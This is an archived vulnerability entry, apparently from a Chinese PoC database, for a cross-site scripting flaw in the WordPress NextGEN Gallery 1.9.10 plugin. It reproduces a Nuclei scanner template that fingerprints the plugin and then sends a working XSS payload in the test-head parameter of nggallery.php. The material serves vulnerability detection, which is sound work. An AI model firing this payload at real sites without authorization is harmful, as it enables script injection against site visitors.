---
title: 'wp-nextgen-xss: WordPress NextGEN Gallery 1.9.10 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress NextGEN Gallery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-nextgen-xss.yaml
biupoc_url: https://poc.biu.life/ti/9zPPwfJHZQ_mL1RxJ8HIMJvm3F9anH07gccQp5QzgYUIF75200-YaMRUZu2_pJoLD3Kv2Lp7Vg65hkjmj89XUhFUcR6yCF4oq24jS9HfzQCUvBBelDcNf-unoHVAXA
references:
- https://www.exploit-db.com/exploits/38178
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-nextgen-xss.yaml
- https://www.cvedetails.com/version/506900/Imagely-Nextgen-Gallery-1.9.10.html
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2013-0291
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/nextgen-gallery/nextgen-gallery-197-cross-site-scripting
- https://wpscan.com/vulnerability/357d1b2e-42c9-485a-8804-49b90cf27562/
- https://www.coresecurity.com/core-labs/advisories/nextgen-gallery-xss-vulnerability
- https://scanrepeat.com/vulnerability-database/nextgen-gallery-cross-site-scripting
---

# wp-nextgen-xss: WordPress NextGEN Gallery 1.9.10 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9zPPwfJHZQ_mL1RxJ8HIMJvm3F9anH07gccQp5QzgYUIF75200-YaMRUZu2_pJoLD3Kv2Lp7Vg65hkjmj89XUhFUcR6yCF4oq24jS9HfzQCUvBBelDcNf-unoHVAXA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress NextGEN Gallery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress NextGEN Gallery 1.9.10 plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-nextgen-xss

info:
  name: WordPress NextGEN Gallery 1.9.10 - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress NextGEN Gallery 1.9.10 plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/38178
    - http://web.archive.org/web/20210123110617/https://www.securityfocus.com/bid/57200/info
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: wp-plugin,edb,wordpress,xss,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/nextgen-gallery/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - '= NextGEN Gallery'

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/nextgen-gallery/nggallery.php?test-head=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205de24de1b1028faacfc0d1fec6e7a6324e6501455f29d0e53248b62360d0790e022100fac676bdb92e62aff51cb01ec7e091f86dc05accba4e13dd119de659e68ed715:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-nextgen-xss-wordpress-nextgen-gallery-1-9-10-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-nextgen-xss-wordpress-nextgen-gallery-1-9-10-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-nextgen-xss.yaml
- https://www.exploit-db.com/exploits/38178
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-nextgen-xss.yaml
- https://www.cvedetails.com/version/506900/Imagely-Nextgen-Gallery-1.9.10.html
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2013-0291
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/nextgen-gallery/nextgen-gallery-197-cross-site-scripting
- https://wpscan.com/vulnerability/357d1b2e-42c9-485a-8804-49b90cf27562/
- https://www.coresecurity.com/core-labs/advisories/nextgen-gallery-xss-vulnerability
- https://scanrepeat.com/vulnerability-database/nextgen-gallery-cross-site-scripting
